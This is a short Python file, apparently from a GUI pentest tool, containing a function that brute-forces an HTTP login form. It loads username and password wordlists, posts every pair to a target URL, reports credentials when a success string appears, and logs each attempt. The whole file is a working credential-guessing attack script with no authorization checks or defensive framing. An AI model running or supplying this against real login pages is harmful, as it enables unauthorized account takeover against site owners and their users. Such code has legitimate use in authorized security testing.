import requests

def brute_force_http_login(url, username_list_path, password_list_path, success_string, output_log):
    output_log.insert('end', f"[INFO] Starting HTTP login brute-force for {url}\n")
    output_log.see('end')

    try:
        with open(username_list_path, 'r') as user_file:
            usernames = [line.strip() for line in user_file if line.strip()]
        with open(password_list_path, 'r') as pass_file:
            passwords = [line.strip() for line in pass_file if line.strip()]
    except FileNotFoundError as e:
        output_log.insert('end', f"[ERROR] Wordlist file not found: {e.filename}\n")
        output_log.see('end')
        return None

    for username in usernames:
        for password in passwords:
            output_log.insert('end', f"[INFO] Trying {username}:{password}\n")
            output_log.see('end')
            try:
                response = requests.post(url, data={'username': username, 'password': password})
                if success_string in response.text:
                    output_log.insert('end', f"[SUCCESS] Login successful! Username: {username}, Password: {password}\n")
                    output_log.see('end')
                    return {'username': username, 'password': password}
            except requests.exceptions.RequestException as e:
                output_log.insert('end', f"[ERROR] Request failed: {e}\n")
                output_log.see('end')
                return None
    output_log.insert('end', "[INFO] Brute-force completed. No valid credentials found.\n")
    output_log.see('end')
    return None
